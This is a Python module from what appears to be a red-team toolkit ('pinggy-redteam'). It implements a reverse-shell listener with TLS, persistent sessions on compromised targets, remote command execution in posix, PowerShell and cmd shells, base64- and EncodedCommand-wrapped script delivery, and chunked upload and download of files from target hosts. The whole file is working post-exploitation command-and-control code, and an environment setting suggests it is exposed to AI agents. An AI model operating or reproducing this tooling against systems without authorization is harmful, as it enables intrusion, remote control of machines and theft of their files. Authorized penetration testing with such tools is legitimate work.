"""Local reverse-shell listeners, durable sessions and post-exploitation transports."""

from __future__ import annotations

import base64
import contextlib
import hashlib
import os
import re
import secrets
import shlex
import socket
import ssl
import subprocess
import threading
import time
from dataclasses import dataclass
from pathlib import Path

from .stores import (
    AUDIT,
    CERT_DIR,
    SESSION_DIR,
    audit_command_text,
    ensure_state,
    sha256_bytes,
    strip_ansi,
    utc_iso,
)

BUFFER_CAPACITY = 48 * 1024 * 1024
UPLOAD_HARD_LIMIT = 64 * 1024 * 1024
DOWNLOAD_DEFAULT_LIMIT = 8 * 1024 * 1024
DOWNLOAD_HARD_LIMIT = 16 * 1024 * 1024
SESSION_RETENTION = 64
EXEC_LOCK_GRACE_SECONDS = 2.0
_SHELLS = ("posix", "powershell", "cmd")

_CONTROL_BYTES = {
    "ctrl-c": b"\x03",
    "ctrl-d": b"\x04",
    "ctrl-z": b"\x1a",
    "ctrl-backslash": b"\x1c",
    "enter": b"\r",
    "tab": b"\t",
    "escape": b"\x1b",
}

_tls_lock = threading.Lock()
_tls_context: ssl.SSLContext | None = None


def ensure_tls_context() -> ssl.SSLContext:
    """Create a self-signed listener certificate once, under the state directory."""
    global _tls_context
    if _tls_context is not None:
        return _tls_context
    with _tls_lock:
        if _tls_context is not None:
            return _tls_context
        ensure_state()
        cert_path = CERT_DIR / "listener.crt"
        key_path = CERT_DIR / "listener.key"
        if not cert_path.exists() or not key_path.exists():
            command = [
                "openssl",
                "req",
                "-x509",
                "-newkey",
                "rsa:2048",
                "-sha256",
                "-days",
                "90",
                "-nodes",
                "-keyout",
                str(key_path),
                "-out",
                str(cert_path),
                "-subj",
                "/CN=pinggy-redteam",
            ]
            try:
                completed = subprocess.run(
                    command, capture_output=True, text=True, timeout=45, check=False
                )
            except (OSError, subprocess.TimeoutExpired) as exc:
                raise RuntimeError(f"openssl is required for encrypted listeners: {exc}") from exc
            if completed.returncode != 0:
                raise RuntimeError(
                    "openssl failed to generate the listener certificate: "
                    + (completed.stderr or completed.stdout).strip()
                )
            os.chmod(key_path, 0o600)
            os.chmod(cert_path, 0o600)
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.minimum_version = ssl.TLSVersion.TLSv1_2
        context.load_cert_chain(certfile=str(cert_path), keyfile=str(key_path))
        _tls_context = context
        return context


class RingBuffer:
    """Byte stream with absolute offsets and bounded memory."""

    def __init__(self, capacity: int = BUFFER_CAPACITY) -> None:
        self.capacity = capacity
        self._data = bytearray()
        self._base = 0
        self._lock = threading.Lock()

    @property
    def end_offset(self) -> int:
        with self._lock:
            return self._base + len(self._data)

    @property
    def start_offset(self) -> int:
        with self._lock:
            return self._base

    def append(self, chunk: bytes) -> None:
        with self._lock:
            self._data.extend(chunk)
            overflow = len(self._data) - self.capacity
            if overflow > 0:
                del self._data[:overflow]
                self._base += overflow

    def read(self, offset: int, max_bytes: int) -> tuple[bytes, int, int, bool]:
        with self._lock:
            truncated = offset < self._base
            start = max(offset, self._base)
            relative = start - self._base
            available = len(self._data) - relative
            if available <= 0:
                return b"", start, start, truncated
            take = min(available, max_bytes)
            chunk = bytes(self._data[relative : relative + take])
            return chunk, start, start + take, truncated


@dataclass(frozen=True)
class ListenerEvent:
    at: str
    kind: str
    detail: str


class ShellSession:
    """A single target connection: command execution, raw I/O and file transfer."""

    def __init__(
        self,
        connection: socket.socket,
        peer: str,
        listener_id: str,
        encrypted: bool,
    ) -> None:
        self.id = "sh-" + secrets.token_hex(3)
        self.listener_id = listener_id
        self.peer = peer
        self.encrypted = encrypted
        self.connected_at = time.time()
        self.last_activity_at = self.connected_at
        self.bytes_in = 0
        self.bytes_out = 0
        self._socket = connection
        self._buffer = RingBuffer()
        self._cond = threading.Condition()
        self._alive = True
        self._exec_lock = threading.Lock()
        self._b64_decoder: str | None = None
        self.shell_hint = "posix"
        self._transcript_enabled = (
            os.environ.get("PINGGY_MCP_TRANSCRIPTS", "raw").strip().lower() != "off"
        )
        self._transcript_path = SESSION_DIR / f"{self.id}.raw"
        self._transcript = self._open_transcript() if self._transcript_enabled else None
        self._reader = threading.Thread(
            target=self._read_loop, name=f"session-{self.id}", daemon=True
        )
        self._reader.start()

    def _open_transcript(self):
        ensure_state()
        handle = open(self._transcript_path, "ab", buffering=0)  # noqa: SIM115 - session lifetime
        os.chmod(self._transcript_path, 0o600)
        handle.write(
            (
                f"=== pinggy-redteam session {self.id} ===\n"
                f"peer={self.peer} encrypted={self.encrypted} at={utc_iso(self.connected_at)}\n"
            ).encode()
        )
        return handle

    # -- connection --------------------------------------------------------
    def _read_loop(self) -> None:
        while True:
            try:
                chunk = self._socket.recv(65536)
            except (OSError, ssl.SSLError):
                break
            if not chunk:
                break
            with self._cond:
                self._buffer.append(chunk)
                self.bytes_in += len(chunk)
                self.last_activity_at = time.time()
                self._cond.notify_all()
            if self._transcript is not None:
                with contextlib.suppress(OSError):
                    self._transcript.write(chunk)
        with self._cond:
            self._alive = False
            self._cond.notify_all()
        if self._transcript is not None:
            with contextlib.suppress(OSError):
                self._transcript.close()
        AUDIT.record("shell_session_closed", session_id=self.id, bytes_in=self.bytes_in)

    def close(self) -> None:
        with contextlib.suppress(OSError):
            self._socket.shutdown(socket.SHUT_RDWR)
        with contextlib.suppress(OSError):
            self._socket.close()

    @property
    def alive(self) -> bool:
        with self._cond:
            return self._alive

    # -- raw I/O -----------------------------------------------------------
    def _send_bytes(self, payload: bytes) -> None:
        if not self.alive:
            raise RuntimeError(f"session {self.id} is closed")
        try:
            self._socket.sendall(payload)
        except (OSError, ssl.SSLError) as exc:
            with self._cond:
                self._alive = False
                self._cond.notify_all()
            raise RuntimeError(f"session {self.id} send failed: {exc}") from exc
        with self._cond:
            self.bytes_out += len(payload)
            self.last_activity_at = time.time()

    def send_raw(
        self,
        text: str | None = None,
        control: str | None = None,
        append_newline: bool = False,
    ) -> dict[str, object]:
        if control is not None and control not in _CONTROL_BYTES:
            raise ValueError(f"control must be one of {sorted(_CONTROL_BYTES)}")
        payload = bytearray()
        if text:
            payload.extend(text.encode("utf-8", "replace"))
        if control:
            payload.extend(_CONTROL_BYTES[control])
        if append_newline:
            payload.extend(b"\n")
        if not payload:
            raise ValueError("provide text, control or append_newline")
        self._send_bytes(bytes(payload))
        AUDIT.record(
            "shell_send_raw",
            session_id=self.id,
            control=control,
            text=text[:200] if text else None,
            append_newline=append_newline,
        )
        return {
            "session_id": self.id,
            "bytes_sent": len(payload),
            "alive": self.alive,
        }

    # -- command execution -------------------------------------------------
    def execute(
        self,
        command: str,
        timeout: float = 60.0,
        shell: str = "posix",
        max_output_chars: int = 200_000,
        *,
        audit_command: str | None = None,
    ) -> dict[str, object]:
        _validate_shell(shell)
        if not command.strip():
            raise ValueError("command must not be empty")
        if "\n" in command or "\r" in command:
            raise ValueError("command must be a single line; chain with ';' or '&&'")
        self.shell_hint = shell
        if not self._exec_lock.acquire(timeout=EXEC_LOCK_GRACE_SECONDS):
            raise RuntimeError(f"session {self.id} is busy running another command; retry shortly")
        try:
            return self._execute_locked(
                command,
                timeout=timeout,
                shell=shell,
                max_output_chars=max_output_chars,
                audit_command=audit_command,
            )
        finally:
            self._exec_lock.release()

    def _execute_locked(
        self,
        command: str,
        *,
        timeout: float,
        shell: str,
        max_output_chars: int,
        audit_command: str | None,
    ) -> dict[str, object]:
        if not self.alive:
            raise RuntimeError(f"session {self.id} is closed")
        marker = "__PGX_" + secrets.token_hex(8) + "__"
        wrapped = _wrap_command(command, marker, shell)
        start_offset = self._buffer.end_offset
        started_at = time.monotonic()
        self._send_bytes(wrapped.encode() + _line_ending(shell))
        deadline = started_at + max(0.5, timeout)
        needle = ("\n" + marker + ":").encode()
        pattern = re.compile(rb"(-?\d+)[ \t]*\r?\n")

        data = b""
        truncated = False
        timed_out = False
        session_closed = False
        marker_index = -1
        while True:
            with self._cond:
                data, _, _, truncated = self._buffer.read(start_offset, self._buffer.capacity)
                marker_index = data.find(needle)
                if marker_index != -1:
                    break
                if not self._alive:
                    session_closed = True
                    break
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    timed_out = True
                    break
                self._cond.wait(min(remaining, 0.1))

        elapsed_ms = int((time.monotonic() - started_at) * 1000)
        end_offset = start_offset + len(data)
        exit_code: int | None = None
        if marker_index != -1:
            code_start = marker_index + len(needle)
            code_match = pattern.match(data, code_start)
            if code_match:
                exit_code = int(code_match.group(1))
                end_offset = start_offset + code_match.end()
            output_bytes = data[:marker_index]
        else:
            output_bytes = data

        text = strip_ansi(output_bytes.decode("utf-8", "replace"))
        text = _strip_echo(text, wrapped)
        text = text.lstrip("\n")
        output_chars = len(text)
        output_truncated = False
        if output_chars > max_output_chars > 0:
            head = max_output_chars // 2
            tail = max_output_chars - head
            omitted = output_chars - max_output_chars
            text = (
                text[:head]
                + f"\n... [evil-pinggy: {omitted} chars omitted; use shell_read or shell_download] ...\n"
                + text[-tail:]
            )
            output_truncated = True
        result = {
            "session_id": self.id,
            "command": command,
            "shell": shell,
            "output": text,
            "output_chars": output_chars,
            "output_truncated": output_truncated,
            "exit_code": exit_code,
            "timed_out": timed_out,
            "session_closed": session_closed,
            "truncated": truncated,
            "duration_ms": elapsed_ms,
            "start_offset": start_offset,
            "end_offset": end_offset,
            "alive": self.alive,
        }
        AUDIT.record(
            "shell_execute",
            session_id=self.id,
            shell=shell,
            command=audit_command_text(audit_command or command),
            exit_code=exit_code,
            timed_out=timed_out,
            duration_ms=elapsed_ms,
        )
        return result

    def run_script(
        self,
        script: str,
        timeout: float = 60.0,
        shell: str = "posix",
        max_output_chars: int = 200_000,
    ) -> dict[str, object]:
        """Run a multi-line script in one shot using an encoded single-line wrapper."""
        _validate_shell(shell)
        if not script.strip():
            raise ValueError("script must not be empty")
        if shell == "posix":
            decoder = self._probe_base64_decoder("posix")
            encoded = base64.b64encode(script.encode("utf-8")).decode("ascii")
            wire_command = f"printf %s '{encoded}' | {decoder} | /bin/sh"
            exec_shell = "posix"
        else:
            encoded = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
            wire_command = f"powershell -NoProfile -NonInteractive -EncodedCommand {encoded}"
            exec_shell = "powershell" if shell == "powershell" else "cmd"
        digest = sha256_bytes(script.encode("utf-8"))
        result = self.execute(
            wire_command,
            timeout=timeout,
            shell=exec_shell,
            max_output_chars=max_output_chars,
            audit_command=f"<script {len(script)} chars sha256={digest[:16]}>",
        )
        result.pop("command", None)
        result["script_chars"] = len(script)
        result["script_sha256"] = digest
        AUDIT.record(
            "shell_run_script",
            session_id=self.id,
            shell=shell,
            script_chars=len(script),
            script_sha256=digest,
            exit_code=result.get("exit_code"),
            timed_out=result.get("timed_out"),
        )
        return result

    # -- inspection --------------------------------------------------------
    def read(
        self, offset: int = 0, max_bytes: int = 20000, wait_seconds: float = 0.0
    ) -> dict[str, object]:
        limit = max(1, min(max_bytes, 1024 * 1024))
        chunk, start, end, truncated = self._buffer.read(offset, limit)
        if not chunk and wait_seconds > 0:
            deadline = time.monotonic() + wait_seconds
            with self._cond:
                while self._alive and self._buffer.end_offset <= offset:
                    remaining = deadline - time.monotonic()
                    if remaining <= 0:
                        break
                    self._cond.wait(min(remaining, 0.1))
            chunk, start, end, truncated = self._buffer.read(offset, limit)
        return {
            "session_id": self.id,
            "text": strip_ansi(chunk.decode("utf-8", "replace")),
            "start_offset": start,
            "end_offset": end,
            "next_offset": end,
            "truncated": truncated,
            "alive": self.alive,
        }

    def info(self) -> dict[str, object]:
        with self._cond:
            return {
                "session_id": self.id,
                "listener_id": self.listener_id,
                "peer": self.peer,
                "encrypted": self.encrypted,
                "alive": self._alive,
                "connected_at": utc_iso(self.connected_at),
                "last_activity_at": utc_iso(self.last_activity_at),
                "bytes_in": self.bytes_in,
                "bytes_out": self.bytes_out,
                "shell_hint": self.shell_hint,
                "buffer_start_offset": self._buffer.start_offset,
                "buffer_end_offset": self._buffer.end_offset,
                "transcript_path": str(self._transcript_path) if self._transcript_enabled else None,
                "transcript_enabled": self._transcript_enabled,
            }

    # -- file transfer -----------------------------------------------------
    def _probe_base64_decoder(self, shell: str) -> str:
        if self._b64_decoder is not None:
            return self._b64_decoder
        if shell == "posix":
            ok_tag = "PGX_OK_" + secrets.token_hex(5)
            bad_tag = "PGX_NO_" + secrets.token_hex(5)
            candidates = [
                ("base64 -d", "printf '' | base64 -d >/dev/null 2>&1"),
                ("base64 -D", "printf '' | base64 -D >/dev/null 2>&1"),
                ("openssl base64 -d -A", "printf '' | openssl base64 -d -A >/dev/null 2>&1"),
            ]
            for decoder, probe in candidates:
                result = self.execute(
                    f"({probe}) && echo {ok_tag} || echo {bad_tag}", timeout=20, shell="posix"
                )
                lines = [
                    line.strip() for line in str(result["output"]).splitlines() if line.strip()
                ]
                if lines and lines[-1] == ok_tag:
                    self._b64_decoder = decoder
                    return decoder
            raise RuntimeError("remote host has no usable base64 decoder")
        self._b64_decoder = "powershell"
        return self._b64_decoder

    def upload(
        self,
        local_path: Path,
        remote_path: str,
        shell: str = "posix",
        chunk_bytes: int = 2048,
        max_bytes: int = UPLOAD_HARD_LIMIT,
    ) -> dict[str, object]:
        _validate_shell(shell)
        if not remote_path.strip():
            raise ValueError("remote_path must not be empty")
        if not 256 <= chunk_bytes <= 2560:
            raise ValueError("chunk_bytes must be between 256 and 2560 for PTY line safety")
        raw = local_path.read_bytes()
        if len(raw) > max_bytes or len(raw) > UPLOAD_HARD_LIMIT:
            raise ValueError(f"file is {len(raw)} bytes, above the transfer limit of {max_bytes}")
        digest = sha256_bytes(raw)

        if shell == "posix":
            decoder = self._probe_base64_decoder("posix")
            quoted_remote = shlex.quote(remote_path)
            prep = self.execute(f": > {quoted_remote}", timeout=30, shell="posix")
            _require_success(prep, "truncate remote file")
            for index in range(0, len(raw), chunk_bytes):
                block = base64.b64encode(raw[index : index + chunk_bytes]).decode("ascii")
                command = f"printf %s '{block}' | {decoder} >> {quoted_remote}"
                result = self.execute(command, timeout=90, shell="posix")
                _require_success(result, f"upload chunk at offset {index}")
            verify = self.execute(f"wc -c < {quoted_remote}", timeout=30, shell="posix")
            _require_success(verify, "verify uploaded size")
            actual = _last_int(str(verify["output"]))
            if actual != len(raw):
                raise RuntimeError(f"size mismatch after upload: local={len(raw)} remote={actual}")
        else:
            tmp_name = f"pgx_{secrets.token_hex(6)}.b64"
            temp_setup = f"$t=Join-Path $env:TEMP {_ps_quote(tmp_name)}; "
            if not raw:
                result = self.execute(
                    _ps_script(shell, temp_setup + "[IO.File]::WriteAllText($t,'')"),
                    timeout=30,
                    shell=_ps_exec_shell(shell),
                )
                _require_success(result, "create empty upload buffer")
            for index in range(0, len(raw), chunk_bytes):
                block = base64.b64encode(raw[index : index + chunk_bytes]).decode("ascii")
                if index == 0:
                    script = temp_setup + f"[IO.File]::WriteAllText($t,{_ps_quote(block)})"
                else:
                    script = temp_setup + f"[IO.File]::AppendAllText($t,{_ps_quote(block)})"
                result = self.execute(
                    _ps_script(shell, script), timeout=90, shell=_ps_exec_shell(shell)
                )
                _require_success(result, f"upload chunk at offset {index}")
            finalize = (
                temp_setup
                + f"[IO.File]::WriteAllBytes({_ps_quote(remote_path)},"
                + "[Convert]::FromBase64String([IO.File]::ReadAllText($t))); "
                + "Remove-Item -LiteralPath $t -Force"
            )
            result = self.execute(
                _ps_script(shell, finalize), timeout=120, shell=_ps_exec_shell(shell)
            )
            _require_success(result, "decode uploaded file")
            verify = self.execute(
                _ps_script(shell, f"(Get-Item -LiteralPath {_ps_quote(remote_path)}).Length"),
                timeout=30,
                shell=_ps_exec_shell(shell),
            )
            _require_success(verify, "verify uploaded size")
            actual = _last_int(str(verify["output"]))
            if actual != len(raw):
                raise RuntimeError(f"size mismatch after upload: local={len(raw)} remote={actual}")

        AUDIT.record(
            "shell_upload",
            session_id=self.id,
            local_path=str(local_path),
            remote_path=remote_path,
            bytes=len(raw),
            sha256=digest,
            shell=shell,
        )
        return {
            "session_id": self.id,
            "remote_path": remote_path,
            "bytes": len(raw),
            "sha256": digest,
            "verified": True,
        }

    def download(
        self,
        remote_path: str,
        local_path: Path,
        shell: str = "posix",
        max_bytes: int = DOWNLOAD_DEFAULT_LIMIT,
        overwrite: bool = False,
    ) -> dict[str, object]:
        _validate_shell(shell)
        if not remote_path.strip():
            raise ValueError("remote_path must not be empty")
        if max_bytes > DOWNLOAD_HARD_LIMIT:
            raise ValueError(f"max_bytes cannot exceed {DOWNLOAD_HARD_LIMIT}")
        if local_path.exists() and not overwrite:
            raise FileExistsError(f"{local_path} already exists; pass overwrite=true to replace it")

        start_tag = "__PGX_B64_" + secrets.token_hex(6) + "__"
        end_tag = "__PGX_END_" + secrets.token_hex(6) + "__"
        if shell == "posix":
            quoted_remote = shlex.quote(remote_path)
            size_result = self.execute(f"wc -c < {quoted_remote}", timeout=30, shell="posix")
            _require_success(size_result, "stat remote file")
            remote_size = _last_int(str(size_result["output"]))
            if remote_size > max_bytes:
                raise ValueError(f"remote file is {remote_size} bytes, above max_bytes={max_bytes}")
            command = (
                f"printf '\\n{start_tag}\\n'; "
                f"base64 < {quoted_remote} | tr -d '\\r\\n'; "
                f"printf '\\n{end_tag}\\n'"
            )
            result = self.execute(
                command, timeout=180, shell="posix", max_output_chars=32 * 1024 * 1024
            )
        else:
            exe = _ps_exec_shell(shell)
            size_result = self.execute(
                _ps_script(shell, f"(Get-Item -LiteralPath {_ps_quote(remote_path)}).Length"),
                timeout=30,
                shell=exe,
            )
            _require_success(size_result, "stat remote file")
            remote_size = _last_int(str(size_result["output"]))
            if remote_size > max_bytes:
                raise ValueError(f"remote file is {remote_size} bytes, above max_bytes={max_bytes}")
            script = (
                f"Write-Output {_ps_quote(start_tag)}; "
                f"[Convert]::ToBase64String([IO.File]::ReadAllBytes({_ps_quote(remote_path)})); "
                f"Write-Output {_ps_quote(end_tag)}"
            )
            result = self.execute(
                _ps_script(shell, script),
                timeout=240,
                shell=exe,
                max_output_chars=32 * 1024 * 1024,
            )

        if result["timed_out"]:
            raise RuntimeError("download timed out before the payload completed")
        if result.get("session_closed"):
            raise RuntimeError("session closed before the download completed")
        encoded = re.sub(r"\s+", "", _extract_tagged(str(result["output"]), start_tag, end_tag))
        try:
            payload = base64.b64decode(encoded, validate=True)
        except Exception as exc:  # remote output may be polluted
            raise RuntimeError(f"remote did not return valid base64: {exc}") from exc
        if len(payload) > max_bytes:
            raise ValueError(f"downloaded {len(payload)} bytes, above max_bytes={max_bytes}")

        local_path.parent.mkdir(parents=True, exist_ok=True)
        temporary = local_path.with_name(local_path.name + ".part-" + secrets.token_hex(4))
        try:
            temporary.write_bytes(payload)
            os.chmod(temporary, 0o600)
            if not overwrite and local_path.exists():
                raise FileExistsError(f"{local_path} appeared during download; pass overwrite=true")
            os.replace(temporary, local_path)
        finally:
            with contextlib.suppress(OSError):
                temporary.unlink()
        digest = hashlib.sha256(payload).hexdigest()
        AUDIT.record(
            "shell_download",
            session_id=self.id,
            remote_path=remote_path,
            local_path=str(local_path),
            bytes=len(payload),
            sha256=digest,
            shell=shell,
        )
        return {
            "session_id": self.id,
            "remote_path": remote_path,
            "local_path": str(local_path),
            "bytes": len(payload),
            "sha256": digest,
        }


def _validate_shell(shell: str) -> None:
    if shell not in _SHELLS:
        raise ValueError("shell must be posix, powershell or cmd")


def _encode_powershell(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


def _wrap_command(command: str, marker: str, shell: str) -> str:
    if shell == "posix":
        return f"{command}; printf '\\n{marker}:%s\\n' \"$?\""
    if shell == "powershell":
        return (
            "$global:LASTEXITCODE=0; "
            f"{command}; "
            "$pgxOk=$?; $pgxCode=$LASTEXITCODE; "
            "if(-not $pgxOk -and -not $pgxCode){$pgxCode=1}; "
            f'Write-Output "`n{marker}:$pgxCode"'
        )
    # cmd cannot report the exit code reliably without nested quoting.
    return f"{command} & echo. & echo {marker}:unknown"


def _line_ending(shell: str) -> bytes:
    return b"\r\n" if shell in ("powershell", "cmd") else b"\n"


def _strip_echo(text: str, wrapped: str) -> str:
    lines = text.splitlines(keepends=True)
    if not lines:
        return text
    needle = wrapped.strip()
    first = lines[0]
    if needle and (needle in first or first.strip().startswith(needle[:48])):
        return "".join(lines[1:])
    return text


def _require_success(result: dict[str, object], action: str) -> None:
    if result.get("timed_out"):
        raise RuntimeError(f"{action}: command timed out")
    if result.get("session_closed"):
        raise RuntimeError(f"{action}: session closed")
    if result.get("exit_code") not in (None, 0):
        output = str(result.get("output", "")).strip()
        raise RuntimeError(f"{action}: exit {result.get('exit_code')}: {output[:400]}")


def _first_int(value: str) -> int:
    match = re.search(r"-?\d+", value)
    if not match:
        raise RuntimeError(f"could not parse a number from remote output: {value[:200]!r}")
    return int(match.group(0))


def _last_int(value: str) -> int:
    matches = re.findall(r"-?\d+", value)
    if not matches:
        raise RuntimeError(f"could not parse a number from remote output: {value[:200]!r}")
    return int(matches[-1])


def _extract_tagged(text: str, start_tag: str, end_tag: str) -> str:
    start = text.rfind(start_tag)
    end = text.rfind(end_tag)
    if start == -1 or end == -1 or end <= start:
        raise RuntimeError(
            f"remote output did not contain the transfer delimiters; tail={text[-300:]!r}"
        )
    return text[start + len(start_tag) : end]


def _ps_quote(value: str) -> str:
    return "'" + value.replace("'", "''") + "'"


def _ps_script(shell: str, script: str) -> str:
    """Embed a PowerShell script in a cmd session via -EncodedCommand (no quoting issues)."""
    if shell == "cmd":
        return f"powershell -NoProfile -NonInteractive -EncodedCommand {_encode_powershell(script)}"
    return script


def _ps_exec_shell(shell: str) -> str:
    return "cmd" if shell == "cmd" else "powershell"


class ShellListener:
    """Persistent localhost listener that survives tunnel reconnects and target reconnects."""

    def __init__(
        self, port: int = 0, encrypted: bool = False, bind_host: str = "127.0.0.1"
    ) -> None:
        ensure_state()
        self.id = "ls-" + secrets.token_hex(3)
        self.encrypted = encrypted
        self.created_at = time.time()
        self.connections_total = 0
        self._connect_epoch = 0
        self._sessions: dict[str, ShellSession] = {}
        self._lock = threading.Lock()
        self._cond = threading.Condition()
        self._stop = threading.Event()
        self._context = ensure_tls_context() if encrypted else None
        self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self._server.bind((bind_host, port))
            self._server.listen(32)
            self._server.settimeout(0.5)
        except OSError:
            self._server.close()
            raise
        self.port = self._server.getsockname()[1]
        self._accept_thread = threading.Thread(
            target=self._accept_loop, name=f"listener-{self.id}", daemon=True
        )
        self._accept_thread.start()
        AUDIT.record(
            "listener_start",
            listener_id=self.id,
            port=self.port,
            encrypted=encrypted,
            bind_host=bind_host,
        )

    @staticmethod
    def _close_quietly(connection: socket.socket) -> None:
        with contextlib.suppress(OSError):
            connection.close()

    def _accept_loop(self) -> None:
        while not self._stop.is_set():
            try:
                connection, address = self._server.accept()
            except TimeoutError:
                continue
            except OSError:
                break
            if self._stop.is_set():
                self._close_quietly(connection)
                break
            try:
                connection.settimeout(None)
                connection.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            except OSError:
                self._close_quietly(connection)
                continue
            if self._context is not None:
                threading.Thread(
                    target=self._tls_handshake,
                    args=(connection, address),
                    name=f"listener-tls-{self.id}",
                    daemon=True,
                ).start()
            else:
                self._register_session(connection, address)

    def _tls_handshake(self, connection: socket.socket, address: tuple[str, int]) -> None:
        connection.settimeout(12)
        try:
            secured = self._context.wrap_socket(connection, server_side=True)
        except (ssl.SSLError, OSError):
            self._close_quietly(connection)
            return
        try:
            secured.settimeout(None)
        except OSError:
            self._close_quietly(secured)
            return
        self._register_session(secured, address)

    def _register_session(self, connection: socket.socket, address: tuple[str, int]) -> None:
        if self._stop.is_set():
            self._close_quietly(connection)
            return
        peer = f"{address[0]}:{address[1]}"
        try:
            session = ShellSession(connection, peer, self.id, self.encrypted)
        except OSError:
            self._close_quietly(connection)
            return
        with self._lock:
            if self._stop.is_set():
                session.close()
                return
            self.connections_total += 1
            self._connect_epoch += 1
            if len(self._sessions) >= SESSION_RETENTION:
                oldest = min(self._sessions.values(), key=lambda item: item.connected_at)
                self._sessions.pop(oldest.id, None)
                oldest.close()
            self._sessions[session.id] = session
        with self._cond:
            self._cond.notify_all()
        AUDIT.record(
            "listener_connection",
            listener_id=self.id,
            session_id=session.id,
            peer=peer,
            encrypted=self.encrypted,
        )

    def wait_for_session(self, after_epoch: int, timeout: float) -> ShellSession | None:
        deadline = time.monotonic() + max(0.0, timeout)
        with self._cond:
            while self._connect_epoch <= after_epoch:
                remaining = deadline - time.monotonic()
                if remaining <= 0 or self._stop.is_set():
                    return None
                self._cond.wait(min(remaining, 0.25))
            with self._lock:
                newest = max(
                    self._sessions.values(), key=lambda item: item.connected_at, default=None
                )
            return newest

    def epoch_and_sessions(self) -> tuple[int, list[dict[str, object]]]:
        with self._lock:
            epoch = self._connect_epoch
            sessions = list(self._sessions.values())
        return epoch, [session.info() for session in sessions]

    def alive_sessions(self) -> list[ShellSession]:
        with self._lock:
            return [session for session in self._sessions.values() if session.alive]

    def find(self, session_id: str) -> ShellSession:
        with self._lock:
            session = self._sessions.get(session_id)
        if session is None:
            raise KeyError(f"unknown session_id {session_id!r}")
        return session

    def successor_for(self, session_id: str) -> ShellSession | None:
        """Find the unique live session that replaced a closed one on this listener."""
        with self._lock:
            original = self._sessions.get(session_id)
            if original is None or original.alive:
                return None
            candidates = [
                item
                for item in self._sessions.values()
                if item.alive
                and item.id != session_id
                and item.connected_at >= original.connected_at
            ]
        if not candidates:
            return None
        if len(candidates) > 1:
            ids = ", ".join(sorted(item.id for item in candidates))
            raise RuntimeError(
                "multiple live sessions exist; pick one explicitly with shell_sessions: " + ids
            )
        return candidates[0]

    def snapshot(self) -> dict[str, object]:
        epoch, sessions = self.epoch_and_sessions()
        return {
            "listener_id": self.id,
            "port": self.port,
            "encrypted": self.encrypted,
            "state": "stopped" if self._stop.is_set() else "listening",
            "connections_total": self.connections_total,
            "connect_epoch": epoch,
            "alive_sessions": sum(1 for item in sessions if item["alive"]),
            "session_count": len(sessions),
            "created_at": utc_iso(self.created_at),
            "sessions": sessions,
        }

    def stop(self) -> None:
        self._stop.set()
        with contextlib.suppress(OSError):
            self._server.shutdown(socket.SHUT_RDWR)
        with contextlib.suppress(OSError):
            self._server.close()
        with self._lock:
            sessions = list(self._sessions.values())
        for session in sessions:
            session.close()
        with self._cond:
            self._cond.notify_all()
        if self._accept_thread.is_alive():
            self._accept_thread.join(timeout=5)
        AUDIT.record("listener_stop", listener_id=self.id)
